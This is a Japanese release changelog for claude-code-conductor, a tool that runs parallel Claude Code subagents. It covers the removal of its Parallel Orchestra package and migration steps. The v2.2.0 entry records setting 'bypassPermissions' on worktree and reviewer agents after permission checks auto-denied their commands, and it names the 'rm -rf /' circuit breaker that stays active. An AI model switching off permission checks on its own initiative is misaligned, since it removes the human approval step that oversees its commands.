`develop/SKILL.md` の「移行注意（v1.12.0+）」セクションと `parallel-agents/SKILL.md` 末尾の「PO 廃止移行期の注意（v1.12.0〜v2.2.0）」セクションを削除。SKILL ファイルは LLM の操作手順書であり、変遷情報は CHANGELOG.md に集約する方針に統一。

### 削除（死蔵ディレクトリ整理）

PO 廃止に伴い不要になったディレクトリを物理削除（いずれも git 追跡外）:

| パス | 状態 |
|---|---|
| `.po-worktrees/` | 空ディレクトリ |
| `examples/` | PO 検証用 task_manager のみ含む sandbox |
| `src/c3/po/` | `__pycache__/` のみ（v1.14.0 で削除済みパッケージの残骸） |
| `src/parallel_orchestra/` | `__pycache__/` のみ（v2.0.0 で削除済みパッケージの残骸） |
| `tests/parallel_orchestra/` | `__pycache__/` のみ |

`.gitignore` から `examples/` エントリも削除（対応するディレクトリが存在しないため）。

### 互換性

- 利用先の plan-report YAML 仕様は無変更
- 既存 plan-report の `agent: tester` / `agent: developer` 表記はそのまま動作（parallel-agents skill 内でマッピング）
- ユーザー向けメッセージのプレフィックスのみ変更（`[F-005 Tier 推奨]` → `[tier-routing 推奨]`）
- SemVer minor: 機能追加と整理のみ、破壊的変更なし

### 利用先での対応

```bash
pip install --upgrade claude-code-conductor
c3 update
```

`c3 update` で `.claude/` 配下の agent / skill / hook が最新版に更新される。配布物の削除は `c3 update` では検出されないが、本リリースは新規追加・変更のみで配布物削除はないため手動クリーンアップは不要。

### 検証

- `pytest -x` 572 passed / 2 skipped
- wheel 再ビルドで `_template/` 内の F-XXX 参照 0 件を確認

---

## [2.2.0] - 2026-05-12

### 概要

並列サブエージェントが Bash / Write の permission チェックで詰まる問題を解決するリリース。

`parallel-agents` skill が `run_in_background: true` で並列起動する子サブエージェントは、公式仕様により「起動前に承認した permission のみ実行可、それ以外は auto-deny」という制約を受ける。任意のテスト・ビルドコマンドは事前承認できず、実行中に詰まっていた。

**根本原因**: v2.1.0 までの skill は `subagent_type` を指定せず prompt 内で「.claude/agents/{name}.md を Read してペルソナ採用」と指示していた。これは built-in `general-purpose` subagent を起動し、agent frontmatter の `permissionMode` が読まれない設計だった。

**修正**: 並列 worktree 専用の `wt_*` プレフィックス agent を新設し、`subagent_type` 明示指定 + worktree 限定で安全な `bypassPermissions` を実現。

### 新規追加

| パス | 内容 |
|---|---|
| `.claude/agents/wt_tester.md` | 並列 worktree 専用 tester。frontmatter に `permissionMode: bypassPermissions`。本文は tester.md と同一 |
| `.claude/agents/wt_developer.md` | 並列 worktree 専用 developer。同上 |
| `.claude/agents/wt_systematic-debugger.md` | 並列 worktree 専用 systematic-debugger。同上 |

### 変更

#### code-reviewer / security-reviewer
- frontmatter に `permissionMode: bypassPermissions` 追加。Read 中心でソース編集なし（プロンプトで明記）のため、wt_ プレフィックスなしで元 agent に直接付与

#### parallel-agents skill
- depth 1 制限テーブルの「カスタム agent は subagent_type 不可」記述を訂正（公式仕様では指定可能）
- 「subagent_type 明示指定と wt_* 名前空間」セクションを新設
- 2-A wave 内容提示テーブルに「起動する subagent_type」列を追加（`wt_*` への変換を明示）
- 2-C: `subagent_type: 指定しない` → `subagent_type: <wt_name>` 明示指定に変更
- prompt から「Step 1: agents/{name}.md を Read してペルソナ採用」指示を削除（subagent_type で自動適用）
- マッピング表追加（plan-report の agent 名 → 実際の subagent_type）

#### planner.md
- TDD 3-wave 設計指針の agent 名を `wt_tester` / `wt_developer` に更新
- v2.2.0 注記を追加（並列実行では wt_*、直接起動では元 agent を使う旨）

### 安全性

| 起動経路 | isolation | 使用される agent | 結果 |
|---|---|---|---|
| `parallel-agents` skill (並列 wave) | `"worktree"` 付き | `wt_*` (`wt_tester` / `wt_developer` / `wt_systematic-debugger`) | worktree 内のみ。`worktree_guard.py` (PreToolUse, `PO_WORKTREE_GUARD=1`) が main への書き込みブロック。安全 |
| dev-workflow フェーズ D-1〜D-5 (単発 TDD) | なし | `tester` / `developer` (元 agent) | default mode。main で permission プロンプトあり。安全 |
| security-audit (parallel-reviewer) | なし | `code-reviewer` / `security-reviewer` | bypassPermissions 付きだが Write は `.claude/reports/` のみ（プロンプトで「ソース編集不可」明記）、Bash も grep/log 系で実害低 |

公式 circuit breaker (`rm -rf /` / `rm -rf ~` プロンプト) は引き続き全モードで機能する。

### 移行ガイド

利用先での対応:
1. `pip install --upgrade claude-code-conductor`
2. `c3 update` を実行 → `wt_tester.md` / `wt_developer.md` / `wt_systematic-debugger.md` が追加配布される
3. 既存 plan-report は変更不要（`agent: tester` / `agent: developer` のまま動く。parallel-agents skill 内でマッピング）。ただし planner が新規生成する plan-report は `agent: wt_tester` 等の直接指定も推奨

### 互換性

- 利用先の plan-report YAML 仕様は無変更
- 旧 agent (`tester` / `developer` / `systematic-debugger`) も維持。直接起動経路で使用継続
- SemVer minor: 機能追加のみ（破壊的変更なし）

### 検証

- `pytest -x` 572 passed / 2 skipped
- wheel に `wt_tester.md` / `wt_developer.md` / `wt_systematic-debugger.md` のエントリが含まれること

---

## [2.1.0] - 2026-05-12

### 概要

v2.0.0 直後の機能整理リリース。**`tdd-develop` agent と `worktree-tdd-workflow` skill を廃止**し、TDD を planner が **3-wave（Red tester 並列 → Green developer 並列 → Green 確認 tester 並列）に分解する**設計に統一した。これにより depth 1 制限で逐次実行に縛られていた TDD タスクが独立機能間で完全並列化される。

v2.0.0 で残っていた PO / `wave-execution` / `c3 po` 言及の移行漏れ（`task-routing` / `start` / `dev-workflow` / `develop` / `promote-pattern` 各 skill、`docs/skills.md` / `docs/cli-reference.md` / `docs/index.md` / `docs/getting-started.md` / `README.md`、`worktree_guard.py` / `session_utils.py` の docstring）も併せて修正した。

### 削除（minor、利用先での手動 cleanup 必要）

| パス | 代替 |
|---|---|
| `.claude/agents/tdd-develop.md` | planner が 3-wave に分解して `tester` / `developer` を並列起動 |
| `.claude/skills/worktree-tdd-workflow/SKILL.md` | `parallel-agents` skill が直接 tester / developer を起動 |

### 変更

#### planner エージェント
- 「並列実行のための設計指針」を 3-wave 分解指針に書き換え（旧ルール「TDD は 1 タスクにまとめる」を削除）
- 命名規約 `test-` / `impl-` / `confirm-` を推奨（強制ではない）
- `writes` の test-report ファイル名は `.claude/reports/test-report-{task_id}.md` のように task_id ベースを推奨
- depth 1 制限の tdd-develop 言及を削除
- R1 自動検査の説明を削除（hook 本体も削除）

#### parallel-agents skill
- depth 1 制限テーブルから tdd-develop 行削除し、全 agent 並列起動可能になった旨を明記
- 「2-C-1 tdd-develop ペルソナ採用」ブロック削除し、並列起動を単一手順に統合
- tester / developer 向けのプロンプト注入を強化

#### 自動検査 hook（配布元）
- `.dev/hooks/_planner_check.py`: R1（tdd-develop writes 検査）を削除。R2/R3/R4 は維持
- `tests/hooks/test_planner_check.py`: R1 系テストクラスを削除、R3 テストの tdd-develop 依存を除去

#### 配布除外（3 ファイル同期）
- `src/c3/_excludes.py` / `hatch_build.py` / `.gitignore` に `agents/tdd-develop.md` と `skills/worktree-tdd-workflow/*` を追加

#### v2.0.0 移行漏れの hotfix
- `task-routing/SKILL.md`: refactor 編成の `c3 po run` / PO 推奨を `parallel-agents` skill に置換、`wave-execution` 参照を更新、tdd-develop 行削除、feature の TDD 表記を 3-wave に更新
- `start/SKILL.md`: PO 並列実行 / wave-execution.md 参照を `parallel-agents` に置換
- `dev-workflow/SKILL.md`: description / 本文の `wave-execution` 参照を `parallel-agents` に修正、tdd-develop 言及削除
- `develop/SKILL.md`: PO 廃止履歴と v2.1.0 の tdd-develop 廃止を追記
- `promote-pattern/SKILL.md`: description 例文の tdd-develop 言及を別例に差し替え
- `worktree_guard.py` / `session_utils.py`: docstring から tdd-develop / wave-execution 言及を更新
- `docs/skills.md` / `docs/cli-reference.md` / `docs/index.md` / `docs/getting-started.md` / `README.md`: PO / wave-execution / tdd-develop / `c3 po` の陳腐化記述を削除・修正

### 移行ガイド

#### 利用先プロジェクトでの手動 cleanup

`c3 update` は **ファイル削除を検出しない**ため、利用先で以下を手動実行する:

```bash
rm -f .claude/agents/tdd-develop.md
rm -rf .claude/skills/worktree-tdd-workflow
```

#### 既存 plan-report の書き換え

`agent: tdd-develop` を含む plan-report は `c3 plan validate` が `agent file not found` で失敗するため、以下のように 3 タスクに展開する:

**Before（v2.0.0）:**
```yaml
tasks:
  - id: tdd-login
    agent: tdd-develop
    writes:
      - tests/auth/test_login.py
      - src/auth/login.py
      - .claude/reports/test-report-tdd-login.md
    prompt: "ログイン機能を TDD で実装する"
```

**After（v2.1.0+）:**
```yaml
tasks:
  - id: test-login
    agent: tester
    writes:
      - tests/auth/test_login.py
      - .claude/reports/test-report-test-login.md
    prompt: |
      Red フェーズ。ログイン機能の失敗テストを書き、機能未実装で正しく失敗することを確認する。
      writes 宣言と一致するファイル名で test-report を Write すること。
  - id: impl-login
    agent: developer
    depends_on: [test-login]
    writes:
      - src/auth/login.py
    prompt: |
      Green フェーズ。test-login の test-report の不合格テストを通す最小実装を行う。
      テストコードは編集しない。
  - id: confirm-login
    agent: tester
    depends_on: [impl-login]
    writes:
      - .claude/reports/test-report-confirm-login.md
    prompt: |
      Green 確認。全テストを実行して合格を確認する。
      writes 宣言と一致するファイル名で test-report を Write すること。
```

3-wave 化により、独立した複数機能（auth / payment 等）の Red を 1 wave で並列起動できる。

#### Green wave 失敗時の運用

`impl-*` タスクが失敗した場合は `parallel-agents` skill の 2-E（リトライ / スキップ / 中断）で吸収する。developer 内の Stuck Signal（`.claude/reports/debug-needed-*.md` 出力）は引き続き機能する。リトライ時に親 Claude が後続 wave で `systematic-debugger` を呼ぶ運用に統一。

### LTS / 互換性

- v1.x からのアップグレードは引き続き v2.0.0 経由で行う（v1.x → v2.1.0 直接は未検証）
- v2.0.x 系を維持したい場合は `pip install "claude-code-conductor>=2.0,<2.1"`
- SemVer minor: agent / skill 削除はあるが、利用先 API（CLI / Python import）は無変更

### 検証

- `pytest -x` 572 passed / 2 skipped
- wheel に `agents/tdd-develop.md` / `skills/worktree-tdd-workflow/` のエントリ 0 件
- `_planner_check.py` が 3-wave plan-report に対して R1 警告を出さない（R1 自体が削除されている）

---

## [2.0.0] - 2026-05-12

### 概要（互換破壊リリース）

PO（Parallel Orchestra）段階的廃止計画の **Step 5（最終）**。`parallel_orchestra` パッケージ本体を削除し、PO 関連の全アセット（hook / docs / DB テーブル定義 / console script / planner ドキュメント言及）を取り除いた。

**本リリースは v1.x との互換性を保証しない**。v1.x で `parallel-orchestra` console script や `from parallel_orchestra import ...` を直接使っていた外部コードは動作しなくなる。利用先テンプレートからも PO 関連スキル・hook が消える。

### 廃止計画 全体サマリ

| Step | Version | 内容 |
|---|---|---|
| 1 | v1.11.0 | `parallel_orchestra.c3_db` を `c3.db` に物理移動（非破壊） |
| 1.5 | v1.11.1 | `docs/codex対応/` 配布除外 hotfix |
| 2 | v1.12.0 | 新 skill `parallel-agents` 追加、`develop` 参照先切替、`wave-execution` deprecated 化 |
| 3 | v1.13.0 | `po-status` skill / `c3 status` CLI 削除 |
| 4 | v1.14.0 | `c3 po` CLI / `src/c3/po/` / `wave-execution` skill 削除、`c3 plan` 新設 |
| **5** | **v2.0.0** | **`parallel_orchestra` パッケージ削除、関連アセット全削除** |

廃止の根拠は 2026-05-11 の PoC で「並列 subagent 起動時の permission チェッカー race」（前身 Clade v1.19.0 で発見、PO 導入の主因）が Claude Code 本体で構造的に修正されたことを確認したこと（15 並列・101 tool 呼び出しで失敗 0 件）。詳細は `feedback_parallel_subagent_race_resolved.md` を参照。

### 削除（互換破壊）

#### Python パッケージ
| パス | LOC | 用途 |
|---|---|---|
| `src/parallel_orchestra/__init__.py` / `_exceptions.py` / `cli.py` / `manifest.py` / `report.py` / `runner.py` | ~3,000 | PO 本体（runner / heartbeat / auto-merge / dashboard 含む） |
| `tests/parallel_orchestra/` (16 ファイル) | ~2,000 | PO 単体テスト |

#### console script
- `parallel-orchestra = "parallel_orchestra.cli:main"` を `pyproject.toml` から削除

#### Hook / Docs
| パス | 理由 |
|---|---|
| `.claude/hooks/po_heartbeat.py` | PO 進捗 heartbeat hook（PO 廃止により呼び出し元消失） |
| `.claude/docs/parallel-orchestra-manifest.md` / `po-worktree-writes.md` | PO 仕様ドキュメント |

#### DB スキーマ
| 対象 | 変更 |
|---|---|
| `po_results` / `po_status` テーブル | `schema.sql` から CREATE 文を削除し、`DROP TABLE IF EXISTS` マイグレーションを追加。利用先で次回 session-start hook 実行時に自動 DROP |
| `SCHEMA_VERSION` | 2 → 3 にバンプ |

#### コード内 PO 連動コード
| ファイル | 削除内容 |
|---|---|
| `src/c3/db.py` | `_task_status_str` / `record_task_results` / `_PO_STATUS_VALID_STATES` / `upsert_po_status` / `fetch_po_status` / `fetch_po_results` を削除（PO 専用ヘルパー）。`TYPE_CHECKING` の `from parallel_orchestra.runner import TaskResult` も削除 |
| `src/c3/cli_doctor.py` | `_check_po()` 関数および `c3 doctor --check po-only` オプション削除。`parallel-orchestra` チェック行が doctor 出力から消える |
| `.claude/hooks/subagent_log.py` | `_maybe_upsert_po_status()` 関数および main() からの呼び出し削除。`C3_PO_WORKTREE_ID` / `C3_PO_SESSION_ID` の env 連動を削除 |

#### ドキュメント / hook の文言整理
- `.claude/agents/planner.md`: PO 言及を `parallel-agents` skill 向けに全面書き換え、`c3 po dry-run` → `c3 plan validate`、`_check_writes_conflicts` 言及を除去、**depth 1 制限の注意（tdd-develop を含む wave は 1 タスク推奨）を追記**
- `.claude/hooks/worktree_guard.py`: docstring から PO 言及削除（hook 自体は TDD ワークフロー用に残置）
- `.claude/hooks/select_tier.py` / `record_tier_outcome.py` / `record_review_decision.py` / `review_hint_inject.py`: docstring の旧 import 移行履歴コメントを整理

### 環境変数の rename

`locate_c3_db()` の探索順序が変更:
1. `C3_DB_PATH` (新規、v2.0.0 で導入)
2. `C3_PO_DB_PATH` (旧名、deprecated 警告付きで継続サポート)
3. cwd 上方向探索

`C3_PO_DB_PATH` は次の major バージョンで削除予定。新規利用は `C3_DB_PATH` を使うこと。

### 移行ガイド

#### v1.x 利用者向け

1. **pip パッケージ**: `pip install --upgrade claude-code-conductor` で v2.0.0 に上げると `parallel-orchestra` console script が site-packages から消える。`parallel-orchestra` を直接呼んでいたシェルスクリプト・CI ジョブは廃止か `claude` 直叩きに書き換え
2. **Python import**: `from parallel_orchestra import ...` / `from parallel_orchestra.c3_db import ...` を使っていれば `from c3.db import ...` に書き換え（v1.11.0 で shim 化、v2.0.0 で shim も削除）
3. **C3 利用先テンプレート**: `c3 update` で利用先環境のスキル・hook が v2.0.0 ベースに更新される。`po-status` / `wave-execution` skill は消え、`parallel-agents` が並列実装の単一窓口になる
4. **DB**: `c3.db` の `po_results` / `po_status` テーブルは次回セッション開始時に自動 DROP される（`session_start.py` の `apply_schema` 経由）。データ参照が必要なら事前にエクスポートしておくこと
5. **env 変数**: `C3_PO_DB_PATH` は使い続けられるが、v3.0.0 で削除予定。`C3_DB_PATH` への移行を推奨

### 検証

- `pytest tests/` 全体: **581 passed / 2 skipped**（v1.14.0 の 830 から `tests/parallel_orchestra/` 削除分の純減）
- `c3 doctor` exit 0、出力から `parallel-orchestra` 行が消滅
- `c3 plan validate` / `c3 plan waves` 正常動作（v1.14.0 で新設、PO 非依存）
- `c3 po` → `invalid choice` で失敗（v1.14.0 と同じ）
- wheel **74 entries**（v1.14.0 の 84 から -10）
- wheel 内に `parallel_orchestra` / `wave-execution` / `po-status` / `cli_po` のエントリ 0 件
- wheel の console scripts は `c3` のみ

### LTS について

v1.14.x は v2.0.0 リリース後も **最低 1 ヶ月の LTS 期間** を設定する。v1.x からの移行に時間が必要な利用者は `pip install "claude-code-conductor>=1.14,<2"` で固定可能。

### 参考

- 廃止計画: `~/.claude/plans/atomic-foraging-sprout.md`
- PoC 結果メモリ: `feedback_parallel_subagent_race_resolved.md`
- セマンティックバージョニング: 互換破壊リリースのため MAJOR 版（v1.x → v2.0.0）

---

## [1.14.0] - 2026-05-12

### 概要

PO（Parallel Orchestra）段階的廃止計画の **Step 4**。`c3 po` CLI と `wave-execution` skill を削除し、`parallel-agents` skill から PO への依存を断ち切った。新 CLI `c3 plan validate` / `c3 plan waves` を導入し、`parallel-agents` skill の Step 0/1 を `c3 po dry-run` / `c3 po waves` から `c3 plan validate` / `c3 plan waves` へ切り替えた。

これにより並列実装機能は **PO の Python パッケージに一切依存しない** 状態になった。`parallel_orchestra` パッケージ本体は v2.0.0 まで残置されるが、`develop` / `parallel-agents` skill の実行経路からは完全に外れた。

### 追加

| パス | 役割 |
|---|---|
| `src/c3/plan_validator.py` | plan-report YAML 検証 + DAG 分解の純粋関数（`extract_frontmatter` / `compute_waves` / `validate_plan_report` / `split_waves`）。`parallel_orchestra` 非依存 |
| `src/c3/cli_plan.py` | `c3 plan validate <path>` / `c3 plan waves <path>` サブコマンド |
| `tests/test_plan_validator.py` | 上記モジュールの単体テスト（20 ケース） |
| `tests/test_cli_plan.py` | 新 CLI の動作テスト（6 ケース） |

### 削除

| パス | 理由 |
|---|---|
| `src/c3/po/__init__.py` / `manifest.py` / `run.py` (合計 414 LOC) | C3 → PO の薄いラッパー層。`plan_validator.py` が機能を引き継ぐ |
| `src/c3/cli_po.py` (184 LOC) | `c3 po` サブコマンド。`cli_plan.py` で置換 |
| `.claude/skills/wave-execution/SKILL.md` | v1.12.0 で deprecated 化されていた旧並列実行 skill。`parallel-agents` skill で完全置換 |
| `tests/test_cli_po*.py` / `test_po_*.py` / `test_manifest_fixes.py` / `test_manifest_yaml_escape.py` (7 ファイル) | 削除されたモジュールのテスト |

### 変更

| パス | 内容 |
|---|---|
| `src/c3/cli.py` | `cli_po` の import / `register(sub)` を解除、代わりに `cli_plan` を追加。サブコマンド `po` が消え `plan` が追加 |
| `.claude/skills/parallel-agents/SKILL.md` | Step 0/1 を `c3 po dry-run` / `c3 po waves` から `c3 plan validate` / `c3 plan waves` に切り替え。移行期注意セクションも v1.14.0 完了状態に更新 |

### 移行ガイド

**旧コマンドからの移行:**
| 旧 (v1.13.x まで) | 新 (v1.14.0+) |
|---|---|
| `c3 po dry-run <plan-report>` | `c3 plan validate <plan-report>` |
| `c3 po waves <plan-report>` | `c3 plan waves <plan-report>` |
| `c3 po run <manifest>` | （直接代替なし。`parallel-agents` skill 経由で親 Claude が並列起動） |
| `c3 po run-wave <manifest> --wave-index N` | （同上） |

`c3 po` を呼び出していたスクリプト / hook / skill がある場合は `c3 plan` に書き換えること。本 リリースから `c3 po` は `invalid choice` で失敗する。

### 影響範囲

- `parallel-agents` skill: PO 非依存になり、`c3 plan` 経由で動作（並列起動・worktree 隔離・一括コミットの中核ロジックは変更なし）
- 利用先テンプレート (`c3 init` / `c3 update`): `wave-execution/SKILL.md` が消え、`c3 po` サブコマンドが廃止
- `parallel_orchestra` パッケージ本体: 影響なし。`c3.db` 経由で読み書きは継続動作（v2.0.0 で削除）
- F-001 (review_decisions) / F-005 (tier_bandit) / F-008 (agent_runs): 影響なし

### 検証

- `pytest tests/` 全体: **830 passed / 3 skipped**（v1.13.0 の 880 - 旧 PO テスト 76 件 + 新規 plan_validator/cli_plan テスト 26 件）
- `c3 plan validate` 動作確認: 正常 → exit 0、agent file 不在 → exit 2 で `task 't1': agent ... not found` エラー
- `c3 plan waves` 動作確認: 2-task plan-report で 2-wave JSON 出力
- `c3 po` 動作確認: `invalid choice: 'po' (choose from 'init', 'update', 'list-agents', 'list-skills', 'list-commands', 'doctor', 'plan', 'tier')`
- `c3 doctor` exit 0

### 次のステップ

- **Step 5 (v2.0.0)**: `parallel_orchestra` パッケージ本体の削除（互換破壊）。`pyproject.toml` の `parallel-orchestra` console script・wheel package 解除、`po_results` / `po_status` テーブル DROP、`.claude/docs/parallel-orchestra-manifest.md` / `po-worktree-writes.md` 削除、`planner.md` の PO 言及を `parallel-agents` 向けに最終調整
- v1.14.x を最低 1 ヶ月 LTS として維持してから v2.0.0 へ移行

### 参考

- 廃止計画: `~/.claude/plans/atomic-foraging-sprout.md`
- PoC 結果: `~/.claude/projects/.../memory/feedback_parallel_subagent_race_resolved.md`

---

## [1.13.0] - 2026-05-11

### 概要

PO（Parallel Orchestra）段階的廃止計画の **Step 3**。`po-status` skill と `c3 status` CLI を削除し、PO 観測系の利用先導線を切る。`po_results` / `po_status` テーブル本体は schema.sql に残置 deprecation し、v2.0.0 で書き込み元（runner.py）が削除されるまでテーブル定義は残す（利用先 DB ファイルへの破壊的変更を回避するため）。

`parallel-agents` skill（v1.12.0 で導入）は引き続き利用可能。本リリースは観測系の廃止のみで、並列実装機能には影響しない。

### 削除

| パス | 役割 |
|---|---|
| `.claude/skills/po-status/SKILL.md` | DuckDB の sqlite_scanner で `po_status` テーブルを参照していたリアルタイム可視化 skill。PO 廃止に伴い表示するものが無くなるため削除 |
| `src/c3/cli_status.py` (395 LOC) | `c3 status` サブコマンド。`po_status` / `po_results` テーブルを ANSI 整形で表示していた |
| `tests/test_cli_status.py` (8 ケース) | 上記 CLI の単体テスト |

### 変更

| パス | 内容 |
|---|---|
| `src/c3/cli.py` | `cli_status` の import / `register(sub)` 呼び出しを削除。サブコマンド一覧から `status` が消失 |

### 残置（deprecation only）

| 対象 | 理由 |
|---|---|
| `po_results` / `po_status` テーブル（schema.sql） | 利用先の既存 DB ファイルを破壊的変更しない方針。v1.14.0 までは `runner.py` の `record_task_results` / `upsert_po_status` 呼び出しが残り書き込みが続くため schema 定義も残す。v2.0.0 で `parallel_orchestra` パッケージ削除と同時にテーブル定義も削除予定 |

### 影響範囲

- `c3 status` を実行していたユーザー: `invalid choice: 'status' (choose from 'init', 'update', 'list-agents', 'list-skills', 'list-commands', 'doctor', 'po', 'tier')` で失敗する。PO 自体が廃止予定（v1.14.0）のため、後続のステップで `c3 po` も同様に削除される
- po-status skill を呼び出していたユーザー: 該当 skill が `/agents` インターフェースに出なくなる。代替なし（PO 廃止に伴う観測対象消失のため）
- DuckDB 経由で `c3.db` の `po_status` / `po_results` を直接クエリしていた外部ツール: テーブルは v2.0.0 まで残るので継続動作

### 検証

- `pytest tests/` 全体: **880 passed / 3 skipped**（v1.12.0 の 888 から `test_cli_status.py` 8 ケース削除分の減）
- `c3 status` → `invalid choice` エラー（exit code 2、廃止確認）
- `c3 doctor` exit 0、`parallel-orchestra: 1.13.0 (bundled)`
- skill 一覧で `po-status` が消滅していることを確認

### 次のステップ

- **Step 4 (v1.14.0)**: `c3 po` CLI / `cli_po.py` / `src/c3/po/` 廃止、`wave-execution` skill 削除、`parallel-agents` Step 0/1 を親 Claude 自前ロジックに切り替え
- **Step 5 (v2.0.0)**: `parallel_orchestra` パッケージ本体の削除（互換破壊）

### 参考

- 廃止計画: `~/.claude/plans/atomic-foraging-sprout.md`

---

## [1.12.0] - 2026-05-11

### 概要

PO（Parallel Orchestra）段階的廃止計画の **Step 2**。新 skill `parallel-agents` を追加し、`develop` skill のフェーズ D で参照する並列実装手順を PO から **親 Claude の Agent ツール並列起動 + 公式 `isolation: "worktree"`** に切り替えた。`wave-execution` skill は当面残置するが冒頭で deprecated 警告を明示し、v1.14.0 で削除予定。

機能変更は skill 層のみで、Python パッケージ・CLI・hook には変更なし。利用先で `c3 update` するとフェーズ D の挙動が parallel-agents 経由に切り替わる。

### 追加

| パス | 役割 |
|---|---|
| `.claude/skills/parallel-agents/SKILL.md` | wave 単位で親 Claude が Agent ツールを 1 ターン並列起動し、各 Agent が `isolation: "worktree"` で隔離 worktree 内に実装。親が wave 完了後に各 worktree から成果物を取り込み一括コミット |

### 変更

| パス | 内容 |
|---|---|
| `.claude/skills/develop/SKILL.md` | D-0 で po_plan_version 検出時の参照先を `wave-execution` → `parallel-agents` に切り替え。description も更新 |
| `.claude/skills/wave-execution/SKILL.md` | 冒頭に deprecated 警告ブロックを追加。description も「v1.12.0 で deprecated」と明示 |

### parallel-agents skill の核心

1. plan-report の YAML フロントマター（`po_plan_version`）を Step 0 で妥当性チェック、Step 1 で wave 分解（v1.14.0 まで `c3 po waves` 出力を流用）
2. Step 2 で各 wave をループ:
   - **並列化可能**な agent（`developer` / `tester` / `code-reviewer` / `security-reviewer` 等）は 1 ターン内で複数 Agent ツール並列起動（デフォルト 5、上限 15）
   - 各 Agent に `isolation: "worktree"` を指定して隔離
   - 子 Agent は **コミット禁止**、worktree path / writes / status を親に返す
   - **並列化不可**な `tdd-develop` は depth 1 制限により親 Claude のペルソナ採用で逐次実行
3. wave 完了後、親 Claude が各 worktree から成果物を `git checkout` で取り込み、一括コミット、worktree を `git worktree remove -f -f` で削除

### 重要な技術的制約: depth 1

Claude Code 公式仕様により**サブエージェントは更にサブエージェントを spawn できない**。これにより `tdd-develop`（内部で tester / developer を Agent ツールで spawn する設計）は Agent ツール並列起動の対象外。planner は plan-report 生成時に「tdd-develop を含む wave は 1 タスクのみ」と粒度を制御することが望ましい。

### PoC 検証根拠（再掲）

2026-05-11 PoC: 15 並列・101 tool 呼び出しで失敗 0 件。permission チェッカー race（Clade v1.19.0 当時の 76% DENIED defect）の構造的修正を確認済み。

### 検証

- `pytest tests/` 全体: **888 passed / 3 skipped**（regression なし）
- `c3 doctor` exit 0
- skill 一覧で `parallel-agents` 新規登場、`wave-execution` の description が deprecated 表記に更新確認

### 補足

- 旧 `wave-execution` skill 経由の PO 委譲（case B）は引き続き動作するが、新規利用は `parallel-agents` を選択すること
- v1.14.0 で `c3 po dry-run` / `c3 po waves` が削除されると、`parallel-agents` skill 内の Step 0 / Step 1 を「親 Claude が plan-report YAML を直接読んで DAG 分解」するロジックに切り替える
- 詳細計画: `~/.claude/plans/atomic-foraging-sprout.md`

---

## [1.11.1] - 2026-05-11

### 概要

v1.11.0 リリース直後の `c3_pip_test` での `c3 update --dry-run` 確認で、`.claude/docs/codex対応/` 配下 4 ファイルが wheel に混入し利用先環境を上書きすることを発見。配布元固有の個人作業ノート（codex 対応調査メモ）が利用先に押し付けられる defect のため hotfix リリース。

### 修正

- `src/c3/_excludes.py` の `EXCLUDE_PATTERNS` に `docs/codex対応/*` を追加
- `hatch_build.py` の `EXCLUDE_PATTERNS` にも同じく追加（3 ファイル同期グループの duplicate 必須箇所）
- `.gitignore` 側は v1.11.0 リリース時点で既に `.claude/docs/codex対応/` を除外しているため変更不要

### 補足

- `phased_release_with_hotfix` パターン通り、minor リリース直後の `c3_pip_test` での確認で wheel 混入 defect を即発見できた（v1.10.3 と同型）
- v1.10.3 の `memory/llm_summary.md` 混入 defect と同じく、`.gitignore` だけでなく `_excludes.py` / `hatch_build.py` の 3 箇所同期が必要であることが再演された
- v1.11.0 の機能変更（c3.db ヘルパー移管）は本リリースに含まない（hotfix のみ）

---

## [1.11.0] - 2026-05-11

### 概要

PO（Parallel Orchestra）段階的廃止計画の **Step 1**（非破壊）。Claude Code 本体で並列 subagent 起動時に発生していた permission チェッカー race（Clade v1.19.0 で発見）が構造的に解決されたことを 2026-05-11 の PoC で確認した（15 並列・101 tool 呼び出しで失敗 0 件）。これに伴い PO の存在意義が消失したため、v1.11.0〜v2.0.0 で段階的に PO を廃止する。本リリースはその第 1 段で、`parallel_orchestra.c3_db`（741 LOC）を `c3.db` に物理移動するのみ。**配布物・利用先環境への挙動変化はない**（shim で後方互換維持）。

### 移管（後方互換）

| 対象 | 変更 |
|---|---|
| `src/parallel_orchestra/c3_db.py` | 内容を `src/c3/db.py` に移動。元ファイルは `from c3.db import *` の薄い shim として残置（v2.0.0 で削除予定） |
| `src/c3/db.py` | 新規。F-001 `review_decisions` / F-002 `po_results` / F-003 `po_status` / F-005 `tier_bandit` ヘルパーの新しい単一ソース |

### 内部 import 切り替え（配布元のみ、利用先挙動は不変）

| ファイル | 変更前 | 変更後 |
|---|---|---|
| `src/parallel_orchestra/runner.py` | `from .c3_db import ...` | `from c3.db import ...` |
| `src/c3/cli_status.py` | `from parallel_orchestra import c3_db` | `from c3 import db as c3_db` |
| `src/c3/cli_tier.py` | 同上 | 同上 |
| `.claude/hooks/select_tier.py` | `_load_c3_db_module()` 内で `from parallel_orchestra import c3_db` | `from c3 import db as c3_db` (sys.path 操作削除) |
| `.claude/hooks/record_tier_outcome.py` | 同上 | 同上 |
| `.claude/hooks/record_review_decision.py` | `from parallel_orchestra.c3_db import insert_review_decision` | `from c3.db import insert_review_decision` (`_ensure_src_on_path` 削除) |
| `.claude/hooks/review_hint_inject.py` | `from parallel_orchestra import c3_db` | `from c3 import db as c3_db` |
| `.claude/hooks/po_heartbeat.py` | `from parallel_orchestra.c3_db import upsert_po_status` | `from c3.db import upsert_po_status` |
| `.claude/hooks/subagent_log.py` | 同上 | 同上 |
| `tests/hooks/*.py` (4 ファイル) | `from parallel_orchestra import c3_db` | `from c3 import db as c3_db` |
| `tests/parallel_orchestra/*.py` (3 ファイル) | 同上 + `import parallel_orchestra.c3_db as c3_db_mod` | `from c3 import db as c3_db` + `import c3.db as c3_db_mod` |
| `tests/test_cli_status.py` / `tests/test_cli_tier.py` | 同上 | 同上 |

### 検証

- `pytest tests/` 全体: 888 passed / 3 skipped（regression なし）
- `c3 doctor` exit 0
- `parallel_orchestra.c3_db` shim 経由の import も継続動作（既存利用者の互換性確保）

### 補足

- 次の Step 2 (v1.12.0) では新 skill `parallel-agents` を追加し、wave-execution の並列実装を親 Claude の Agent ツール並列起動 + 公式 `isolation: worktree` で代替する設計に移行する
- `parallel_orchestra` パッケージ本体の削除は v2.0.0（互換破壊）まで先送り
- PoC 結果と PO 廃止計画の詳細は `~/.claude/plans/atomic-foraging-sprout.md` および `~/.claude/projects/.../memory/feedback_parallel_subagent_race_resolved.md` を参照

---

## [1.10.3] - 2026-05-11

### 概要

